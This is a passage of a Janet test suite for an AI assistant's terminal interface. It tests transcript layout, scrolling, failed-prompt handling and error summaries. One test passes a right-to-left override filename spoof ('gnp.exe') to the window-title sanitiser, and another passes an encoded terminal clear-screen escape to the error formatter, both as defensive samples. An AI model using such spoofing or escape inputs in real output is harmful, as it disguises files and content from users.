  (frame/scroll-transcript model :page-up)
  (frame/scroll-transcript model :page-up)
  (frame/compose-frame model)
  (def rows (shown model))
  (check (all |(<= (theme/text-display-width (lay/plain-frame-row $)) (m/transcript-text-width 70)) rows)
         "a page not drawn yet is wrapped to the window too")
  (def at (m/band-window-content-top (model :band)))
  (put model :mark @{:anchor [(+ at 2) 0] :point [(+ at 6) 20]})
  (def marked (select/mark-text model))
  (settle model)
  (check (deep= rows (shown model)) "settled, the same rows show")
  (check (= marked (select/mark-text model)) "and the mark is on its words")
  (check (deep= (plains (session 70 30)) (plains model)) "every row a fresh layout's")
  # A reply arriving meanwhile goes on before the rest is laid out.
  (def live (ig/append-tail-row (model :state) (ig/make-row {:text (answers 0) :at-ms 1700000000000 :turn-id "live"})))
  (frame/render-state model)
  (frame/pin-transcript-bottom model)
  (resize model 90 30)
  (put live :text (string (live :text) " Its newest words."))
  (put live :text-rev 1)
  (frame/render-state model)
  (while (and (model :rewrap) (not (some |(string/find "Its newest words." $) (shown model))))
    (frame/update model (msg/tick))
    (frame/render-state model))
  (check (model :rewrap) "its new words show while the session's older rows are still to come")
  # A short session never waits for a tick.
  (def short (m/make-model :session-id "s"))
  (ig/append-history-rows (short :state) [(ig/make-row {:text (string/slice (answers 0) 0 3000) :hydrated true :log-position 1})])
  (resize short 100 30)
  (resize short 60 30)
  (check (nil? (short :rewrap)) "a short one is laid out at once"))

(deftest "a prompt whose turn failed before the log held it goes back to the composer, and says why"
  (def model (m/make-model :session-id "s-1" :width 100 :height 30))
  (put model :client @{:session-id "s-1" :closed true})
  (def why "the session log could not be written: /h/history.jsonl (No space left on device)")
  (editor/insert (model :editor) "disk full prompt")
  (frame/submit model)
  (def id ((find |(= "disk full prompt" ($ :text)) (ig/transcript-rows (model :state))) :prompt-id))
  (def failed @{"type" "turn.failed" "payload" @{"error" why}
                "metadata" @{"turn_id" "t-1" "command_id" id "occurred_at" "2026-12-22T00:00:00Z"}})
  (frame/fold-event model failed)
  (check (= "disk full prompt" (editor/value (model :editor))) (editor/value (model :editor)))
  (check (empty? (ig/transcript-rows (model :state))) "it is not drawn as sent, nor as a turn that failed")
  (check (= (string "Not sent: " why) (get (composer/active-status model) :text)) (string/format "%j" (composer/active-status model)))
  (check (nil? (model :pending-command-id)) "the shell is free")
  # One whose prompt the log holds failed as a turn: it stays, with its end.
  (frame/submit model)
  (def id ((find |(= "disk full prompt" ($ :text)) (ig/transcript-rows (model :state))) :prompt-id))
  (frame/fold-event model @{"type" "turn.input_committed" "payload" @{"message" "disk full prompt" "disposition" "started" "prompt-id" id}
                            "metadata" @{"turn_id" "t-2" "command_id" id}})
  (frame/fold-event model (merge failed {"metadata" @{"turn_id" "t-2" "command_id" id}}))
  (check (empty? (editor/value (model :editor))))
  (check (find |(string/find "turn failed: the session log" (or ($ :text) "")) (ig/transcript-rows (model :state)))))

(deftest "a question's number is read whole: 12 is the twelfth choice, or none where there are two"
  (def sent @[])
  (defn ask [n]
    (array/clear sent)
    (def model (question-model 90 30 "Pick one" "" (seq [i :range [1 (inc n)]] (string "c" i))))
    (put model :client (answering-lane sent))
    (frame/compose-frame model)
    model)
  (defn press [model code]
    (when-let [d (dialog/current model)] (put d :read-since 0))
    (frame/update model (msg/key code :text (if (bytes? code) code "")))
    (string/join (map uitext/strip-escapes (frame/compose-frame model)) "\n"))
  (defn answered [] (get-in (last sent) ["command" "answer"]))
  (each [n typed want] [[12 ["1" "2"] "c12"] [12 ["1"] "c1"] [12 ["1" "0"] "c10"] [12 ["1" "3" :backspace "1"] "c11"]
                        [12 ["2" :down "1"] "c1"] [2 ["1" "2"] nil] [2 ["5"] nil] [2 ["5" "2"] "c2"] [2 ["1" "2" "1"] "c1"] [2 ["4" "0"] nil]
                        [12 ["1" "3" "1" "1"] "c11"] [12 ["0" "1"] "c1"]
                        [2 ["5" :backspace "2"] "c2"] [2 ["5" :enter "2"] "c2"] [2 ["n" :enter "2"] nil] [12 ["n" "1" "2"] nil]]
    (def model (ask n))
    (each c typed (press model c))
    (check (empty? sent) (string/format "%j answers nothing before Enter" typed))
    (press model :enter)
    (check (= want (answered)) (string/format "of %d, %j then Enter: %q" n typed (answered))))
  (def model (ask 12))
  (press model "1")
  (def shown (press model "2"))
  (check (string/find "12. c12" shown) (string "the choice picked is in view: " shown))
  (def model (ask 2))
  (press model "1")
  (def shown (press model "2"))
  (check (string/find "No choice 12. Pick with ↑↓, then enter" shown) shown))

(deftest "a long session opened: its newest turns show first, the rest is laid out between the keys and nothing shown moves"
  (def at "2026-12-20T10:00:00Z")
  (defn replay [sid turns paras]
    (def frames
      (mapcat (fn [i]
                (seq [[k type payload] :pairs
                      [["turn.started" {}]
                       ["turn.input_committed" {"content" (string "prompt " i) "role" "user" "disposition" "started" "prompt_id" (string "p" i)}]
                       ["turn.assistant_message_completed"
                        {"message" (string/join (seq [p :range [0 paras]] (string "Paragraph " i "." p " says **a thing** with `code`, at a length that wraps where the window is a narrow one.")) "\n\n")}]
                       ["turn.completed" {"message-count" 2 "elapsed-ms" 1000}]]
                      :let [[type payload] type]]
                  {"session_id" sid "event" {"type" type "payload" payload
                                             "metadata" {"turn_id" (string "t" i) "occurred_at" at "log_position" (+ k (* 10 i) 1) "event_id" (string sid i k)}}}))
              (range turns)))
    @{:type :gateway-frame
      :frame @{"session_id" sid "payload" @{"type" "session_stream_resumed" "session_id" sid "accumulated_frames" frames
                                            "replay_chunk_index" 0 "replay_chunk_final" true}}})
  (defn shell [sid]
    (def model (m/make-model :session-id sid :client @{:session-id sid :closed true}))
    (frame/update model (msg/window-size 100 30))
    model)
  (defn shown [model] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn text [model] (string/join (shown model) "\n"))
  (defn tick [model] (frame/update model (msg/tick)))
  (defn settle [model] (tick model) (while (model :rewrap) (tick model)) (frame/compose-frame model) model)
  (defn plains [model] (get-in model [:band :plains]))
  (defn opened [sid turns paras] (def model (shell sid)) (frame/update model (replay sid turns paras)) (settle model))
  (def model (opened "s-from" 1 3))
  (frame/switch-session model "s-LONG0001")
  (frame/update model (replay "s-LONG0001" 8 60))
  (while (not (frame/drawn? model)) (tick model))
  (check (model :rewrap) "its newest turns show before the first ones are laid out")
  (def first-shown (shown model))
  (check (string/find "Paragraph 7.59" (string/join first-shown "\n")) "the end of the session")
  (def fresh (opened "s-LONG0001" 8 60))
  # Up past what is laid out waits for the turns above, and goes where it
  # would have gone.
  (def pages 24)
  (repeat pages (frame/scroll-transcript model :page-up) (frame/compose-frame model))
  (repeat pages (frame/scroll-transcript fresh :page-up))
  (settle model)
  (check (deep= (plains fresh) (plains model)) "every row a whole layout's")
  (check (deep= (array/slice (shown fresh) 0 24) (array/slice (shown model) 0 24)) "the same page")
  # Followed to its end, the rest comes in above without a row moving.
  (def model (shell "s-LONG0001"))
  (frame/update model (replay "s-LONG0001" 8 60))
  (while (not (frame/drawn? model)) (tick model))
  (def w (model :band))
  (defn rows-shown [] (map |(string ($ 1)) (m/band-window-visible w)))
  (def first-shown (rows-shown))
  (def top (m/band-window-content-top w))
  (put model :mark @{:anchor [(+ top 2) 0] :point [(+ top 6) 20]})
  (def marked (select/mark-text model))
  (settle model)
  (check (= marked (select/mark-text model)) "the mark is on its words")
  (put model :mark nil)
  (check (deep= first-shown (rows-shown)) "no row moved")
  # A window too short to name the prompt counts all the lines above: not
  # all are known yet.
  (def short (shell "s-LONG0001"))
  (frame/update short (msg/window-size 60 12))
  (frame/update short (replay "s-LONG0001" 8 60))
  (while (not (frame/drawn? short)) (tick short))
  (def before (text short))
  (settle short)
  (check (peg/find ~(* "↑ " :d+ "+ lines above") before) before)
  (check (peg/find ~(* "↑ " :d+ " lines above") (text short)) (text short))
  # Home waits for the first turn.
  (def home-model (shell "s-LONG0001"))
  (frame/update home-model (replay "s-LONG0001" 8 60))
  (while (not (frame/drawn? home-model)) (tick home-model))
  (frame/scroll-transcript home-model :home)
  (settle home-model)
  (check (string/find "prompt 0" (text home-model)) (text home-model))
  # An /undo and a /redo lay out only what they bring back.
  (defn moved [turns]
    (put model :resync-pending true)
    (frame/update model (replay "s-LONG0001" turns 60))
    (lay/rows-to-lay (model :state) (m/transcript-text-width 100)))
  (check (= 0 (moved 7)) "an /undo leaves every turn as it was laid out")
  (check (string/find "Paragraph 7.59" (text model)) "the turns stay in view till the new ones are drawn")
  (settle model)
  (check (string/find "Paragraph 6.59" (text model)))
  (check (deep= (plains (opened "s-LONG0001" 7 60)) (plains model)))
  (check (< 60 (moved 8) 400) "a /redo lays out the turn it brings back")
  (settle model)
  (check (deep= (plains (opened "s-LONG0001" 8 60)) (plains model)))
  # Left, a session's rows are let go: a shell that opened many keeps one.
  (def rows (table/weak-keys 8))
  ((fn [] (each r (ig/transcript-rows (model :state)) (put rows r true))))
  (frame/switch-session model "s-from")
  (frame/update model (replay "s-from" 1 3))
  (settle model)
  (gccollect)
  (check (empty? rows) (string (length rows) " rows of the session left are still held")))

(deftest "a very long reply opens on its end, and a place kept in it on that place, before all of it is laid out; scrolled meanwhile, nothing shown moves"
  (defn paragraph [turn p]
    (case (% p 7)
      3 (string "- item " turn "." p "\n- its next, long enough to wrap where the window is a narrow one, which this line is there to do\n\n  goes on")
      5 (string "```sh\necho " turn "." p "\n\necho again\n```")
      6 (string "| a | b |\n|---|---|\n| " turn "." p " | cell |")
      (string "Paragraph " turn "." p " says **a thing** with `code`.")))
  (defn shell [turns pin width]
    (def model (m/make-model :session-id "s"))
    (frame/update model (msg/window-size width 30))
    (def state (ig/make-state))
    (eachp [i paras] turns
      (def [turn n] [(string "t" i) (* 10 i)])
      (ig/append-history-rows state
        [(ig/make-row {:kind :text :role "user" :text (string "prompt " i) :turn-id turn :hydrated true :at-ms 1700000000000 :log-position (+ n 1)})
         (ig/make-row {:kind :text :role "assistant" :text (string/join (map |(paragraph i $) (range paras)) "\n\n")
                       :turn-id turn :hydrated true :at-ms 1700000000000 :log-position (+ n 2)})]))
    (put model :state state)
    (when pin (put model :transcript-pin ["s" ;pin]))
    (frame/render-state model)
    model)
  (defn tick [model] (frame/update model (msg/tick)))
  (defn drawn [model] (while (or (not (frame/drawn? model)) (get-in model [:rewrap :seeking])) (tick model)) (frame/compose-frame model) model)
  (defn settle [model] (while (model :rewrap) (tick model)) (frame/compose-frame model) model)
  # The rows as drawn, but for the counts of the lines above, not known yet.
  (defn rows [model] (map |(if (string/find "lines above" ($ 1)) "" (string ($ 1))) (m/band-window-visible (model :band))))
  (defn held [model] (length (get-in model [:band :plains])))
  (def turns [3 150 4 150])
  # On a slow machine a slice is spent before what is shown first is laid out.
  (def slices (map |(get-in (require "/nodecode/tui/frame") [$ :ref]) '[rewrap-slice-seconds rewrap-first-seconds]))
  (def usual (map first slices))
  (loop [[pace seconds] :in [["" usual] [", slowly" [0.0005 0.0005]]]
         :before (map |(put $0 0 $1) slices seconds)
         [place pin width & steps] :in
    [["at its end" nil 100]
     ["at its end, up" nil 44 [:page-up] [:line-up 3] [:page-up]]
     ["at its end, far up" nil 100 ;(seq [_ :range [0 9]] [:page-up]) [:line-down 2]]
     ["at its top, down" [1] 100 [:page-down] [:line-down 5] ;(seq [_ :range [0 9]] [:page-down]) [:line-up 1]]
     ["in a long reply, up and down" [12 40 0 1] 44 [:page-up] [:page-down] [:page-down] [:line-up 2]]
     ["at its top, then its end" [1] 100 [:page-down] [:end]]
     ["down in the last reply" [32 160 0 1] 100 [:page-up]]
     ["at its end, up, at another width" nil 100 [:page-up] [:line-up 3] [:width 60] [:line-up 2]]]
     :let [name (string place pace)]]
    (def model (drawn (shell turns pin width)))
    (check (get-in model [:rewrap :work]) (string name ": shown while the rest is still to come"))
    (def full (settle (shell turns pin width)))
    (check (< (held model) (* 0.8 (held full))) (string/format "%s: %d rows laid out for it of %d" name (held model) (held full)))
    (check (deep= (rows full) (rows model)) (string/format "%s: as it is drawn whole\n%s\n--\n%s" name (string/join (rows model) "\n") (string/join (rows full) "\n")))
    (each [action n] steps
      (each m [model full]
        (if (= action :width)
          (do (frame/update m (msg/window-size n 30)) ((if (= m full) settle drawn) m))
          (frame/scroll-transcript m action n)))
      (while (model :scrolls-due) (tick model)))
    (drawn model)
    (frame/compose-frame full)
    (def shown (rows model))
    (check (deep= (rows full) shown) (string/format "%s, scrolled: as in the whole\n%s\n--\n%s" name (string/join shown "\n") (string/join (rows full) "\n")))
    (check (get-in model [:rewrap :work]) (string name ": scrolled while the rest is still to come"))
    (settle model)
    (check (deep= shown (rows model)) (string/format "%s: no row moved\n%s\n--\n%s" name (string/join shown "\n") (string/join (rows model) "\n")))
    (check (deep= (get-in full [:band :plains]) (get-in model [:band :plains])) (string name ": every row a whole layout's")))
  (map |(put $0 0 $1) slices usual))

(deftest "the window title holds no mark that would turn its text round, and keeps what is drawn"
  (check (= "abc gnp.exe · nodecode" (view/compose-window-title "abc \u202Egnp.exe" :idle)) "a right-to-left override")
  (check (= "ab · nodecode" (view/compose-window-title "a\u2066\u200Fb\u2069\uFEFF" :idle)) "isolates, a direction mark, a byte order mark")
  (each kept ["\u05E9\u05DC\u05D5\u05DD" "e\u0301te\u0301" "\U01F468\u200D\U01F469\u200D\U01F467 x" "日本語"]
    (check (= (string kept " · nodecode") (view/compose-window-title kept :idle)) kept)))

(deftest "a turn stopped while it waited to try again says so under its last attempt, not `Trying again.'"
  (defn said [stopped-at &named disposition silent]
    (def st (ig/make-state))
    (defn at [when type payload] (ig/apply-event st {"type" type "payload" payload "metadata" {"turn_id" "t1" "occurred_at" (string "2026-01-01T10:00:" when ".000Z")}}))
    (at "00" "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"})
    (at "00" "turn.started" {"model" "m1" "provider" "mock"})
    (defn cut [n when how]
      (at when "turn.attempt_voided" {"attempt" n "text" "Half of it" "detail" "the connection closed before the reply was finished" "disposition" how}))
    (defn retry [n when] (at when "turn.provider_retry" {"attempt" n "delay-seconds" 4 "provider" "mock" "detail" "the connection closed before the reply was finished"}))
    (cut 1 "01" "rerun") (retry 1 "01")
    (cut 2 "10" (or disposition "rerun"))
    (retry 2 "10")
    (when silent (retry 3 "20"))
    (at stopped-at "turn.cancelled" {})
    (map |(last (string/split "finished. " ($ :voided))) (filter |(bytes? ($ :voided)) (ig/transcript-rows st))))
  (check (deep= @["Trying again." "Stopped before the next try."] (said "12")) (string/format "in the wait: %q" (said "12")))
  (check (deep= @["Trying again." "Stopped before the next try."] (said "12" :disposition "continued")) "one to be continued as well")
  (check (deep= @["Trying again." "Trying again."] (said "15")) (string/format "the next try was sent: %q" (said "15")))
  # The third attempt said nothing: the second was tried again.
  (check (deep= @["Trying again." "Trying again."] (said "22" :silent true)) (string/format "a later attempt failed: %q" (said "22" :silent true))))

(deftest "a provider's web page or empty answer is said in words: the status's name and the page's title, the page behind a click"
  (def gateway "<html><head><title>502 Bad Gateway</title></head><body><p>oops</p><p>oops</p></body></html>")
  (def proxy "<!DOCTYPE html>\n<html>\n<TITLE lang=\"en\">\n  Blocked &amp; logged\n</TITLE>\n<script>{\"message\": \"no\"}</script>")
  (each [said want hidden]
    [[(string "HTTP 502: " gateway) "HTTP 502 Bad Gateway" 1]
     [(string "HTTP 400: " gateway) "HTTP 400 Bad Request: 502 Bad Gateway" 1]
     [(string "HTTP 403: " proxy) "HTTP 403 Forbidden: Blocked & logged" 6]
     ["HTTP 500: <h1>Oops" "HTTP 500 Internal Server Error, with a web page for a message" 1]
     ["HTTP 402: " "HTTP 402 Payment Required, with no message" 0]
     ["HTTP 499:" "HTTP 499, with no message" 0]
     ["2 images withheld after: HTTP 413: " "2 images withheld after: HTTP 413 Payload Too Large, with no message" 0]
     # None of these is a page.
     ["HTTP 400: <think> is not allowed here" "HTTP 400: <think> is not allowed here" 0]
     ["HTTP 400: max_tokens is too large" "HTTP 400: max_tokens is too large" 0]]
    (check (= want (format/provider-said said)) (string/format "a retry's words: %q" (format/provider-said said)))
    (check (deep= [want hidden] (format/error-summary said)) (string/format "a failure's: %q" (format/error-summary said))))
  (put lay/scope :expanded nil)
  (put lay/scope :detail :standard)
  (put lay/scope :folds (table/weak-keys 8))
  (defn failed [error]
    (def st (ig/make-state))
    (defn at [type payload] (ig/apply-event st {"type" type "payload" payload "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"}}))
    (at "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"})
    (at "turn.provider_retry" {"attempt" 1 "delay-seconds" 0 "provider" "mock" "status" 502 "detail" error})
    (at "turn.failed" {"error" error})
    st)
  (defn shown [row w] (string/join (map string/trim ((lay/llines-rows (lay/row-llines row w) w) 1)) " "))
  (each w [20 24 30 40 60 100]
    (def rows (ig/transcript-rows (failed (string "HTTP 400: " gateway))))
    (def notice (find |(= :system-notice ($ :kind)) rows))
    (def words (shown notice w))
    (check (not (string/find "<" words)) (string/format "%d columns, no tags: %q" w words))
    (check (string/find "more" words) (string/format "%d columns, the page counted: %q" w words))
    (check (string/find "HTTP 400 Bad Request: 502 Bad Gateway" (shown (find |($ :retry-tally) rows) 100)) "and the retries' line says the same")
    (lay/toggle-fold (lay/scope :folds) notice)
    (check (string/find "title" (shown notice w)) (string/format "%d columns, a click shows the page" w))
    (def empty-notice (find |(= :system-notice ($ :kind)) (ig/transcript-rows (failed "HTTP 402: "))))
    (check (string/find "message" (shown empty-notice w)) (string/format "%d columns, nothing said is told: %q" w (shown empty-notice w))))
  (put lay/scope :folds nil))

(deftest "a failed command says its own last words, then its exit code; the count and the code are no lines of it"
  (each [output want hidden]
    [["[text: 2 lines, 70 characters]\nls: cannot access '/none': No such file or directory\n[exit 2]" "ls: cannot access '/none': No such file or directory · exit 2" 0]
     ["[text: 5 lines, 90 characters]\nTraceback (most recent call last):\n  File \"<string>\", line 1, in <module>\n    import json\njson.decoder.JSONDecodeError: Expecting property name\n[exit 1]"
      "json.decoder.JSONDecodeError: Expecting property name · exit 1" 3]
     ["[text: 2 lines, 60 characters]\nmake: *** No rule to make target 'nothing'.  Stop.\n[exit 2]" "make: *** No rule to make target 'nothing'.  Stop. · exit 2" 0]
     ["[text: 3 lines, 50 characters]\nbuilding\nsrc/a.c:3: error: expected ;\n[exit 2]" "src/a.c:3: error: expected ; · exit 2" 1]
     ["killed here\n[exit -9]" "killed here · exit -9" 0]
     # It printed nothing: the code is all there is to say.
     ["[text: 2 lines, 9 characters]\n\n[exit 4]" "[exit 4]" 0]
     ["[exit 4]" "[exit 4]" 0]]
    (def got (format/error-summary output :tail true))
    (check (deep= [want hidden] got) (string/format "%q" got)))
  (check (deep= ["a" 1] (format/error-summary "a\n[exit 2]")) "only a tool's output is read so"))

(deftest "a failed call says what it raised, not the title of a page it printed first"
  (def page "<html><head><title>Welcome</title></head><body>ok</body></html>")
  (each [output want hidden]
    [[(string "[text: 3 lines, 170 characters]\nGET /health HTTP 200: " page "\nsaving report\nERROR in form 1 of 1: disk full: cannot write /srv/report.csv")
      "ERROR in form 1 of 1: disk full: cannot write /srv/report.csv" 2]
     ["{\"message\": \"saved\"}\nERROR in form 1 of 1: disk full" "ERROR in form 1 of 1: disk full" 1]
     [(string "GET / HTTP 500: " page "\nAssertionError: want 200\n[exit 1]") "AssertionError: want 200 · exit 1" 1]
     # The page is the error itself, raised or printed last.
     ["fetching\nERROR in form 1 of 1: HTTP 502: <html>\n<title>502 Bad Gateway</title>\n</html>" "ERROR in form 1 of 1: HTTP 502 Bad Gateway" 4]
     ["fetching\nERROR in form 1 of 1: HTTP 502:" "ERROR in form 1 of 1: HTTP 502 Bad Gateway, with no message" 1]
     [(string "fetching\nHTTP 500: " page "\n[exit 22]") "HTTP 500 Internal Server Error: Welcome · exit 22" 2]]
    (def got (format/error-summary output :tail true))
    (check (deep= [want hidden] got) (string/format "%q" got))))

(deftest "a provider's XML error is said by its message, and an empty JSON body as no message"
  (def xml "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<Error><Code>AccessDenied</Code><Message>Access Denied</Message></Error>")
  (each [said want hidden]
    [[(string "HTTP 400: " xml) "HTTP 400 Bad Request: Access Denied" 2]
     [(string "turn failed: HTTP 403: " xml) "turn failed: HTTP 403 Forbidden: Access Denied" 2]
     ["HTTP 503: <Error><Code>SlowDown</Code><Message></Message></Error>" "HTTP 503 Service Unavailable: SlowDown" 1]
     ["HTTP 400: <?xml version=\"1.0\"?><a/>" "HTTP 400 Bad Request, with no message" 1]
     ["HTTP 400: {}" "HTTP 400 Bad Request, with no message" 0]
     ["HTTP 400: null" "HTTP 400 Bad Request, with no message" 0]
     ["HTTP 400: <html><title>Bad Gate &#8212; way &#x41;&#27;[2J &amp;#65;</title></html>" "HTTP 400 Bad Request: Bad Gate — way A&#27;[2J &#65;" 1]]
    (check (= want (format/provider-said said)) (string/format "a retry's words: %q" (format/provider-said said)))
    (check (= want (format/http-said said)) (string/format "an export's: %q" (format/http-said said)))
    (check (deep= [want hidden] (format/error-summary said)) (string/format "a failure's: %q" (format/error-summary said)))))

(deftest "a stopped turn's thinking is there when its session is opened again, once, over what it had answered"
  (defn at [st type payload] (ig/apply-event st {"type" type "payload" payload "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"}}))
  (each answer [nil "Half an answer"]
    (defn fold [live]
      (def st (ig/make-state))
      (at st "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"})
      (at st "turn.started" {"model" "m1" "provider" "mock"})
      (when live
        (ig/apply-delta st {"type" "reasoning" "text" "pondering"} "t1")
        (when answer (ig/apply-delta st {"type" "text" "text" answer} "t1")))
      (at st "turn.thinking_kept" {"text" "pondering"})
      (when answer (at st "turn.assistant_message_completed" {"message" {"content" answer} "blocks" [{"type" "text" "text" answer}] "interrupted" true}))
      (at st "turn.cancelled" {})
      (map |[($ :kind) (string ($ :text)) (truthy? ($ :voided))] (filter |(= "assistant" ($ :role)) (ig/transcript-rows st))))
    (def want @[[:reasoning "pondering" true] ;(if answer [[:text answer true]] [])])
    (check (deep= want (fold true)) (string/format "live: %q" (fold true)))
    (check (deep= want (fold false)) (string/format "opened again: %q" (fold false)))))

(finish)
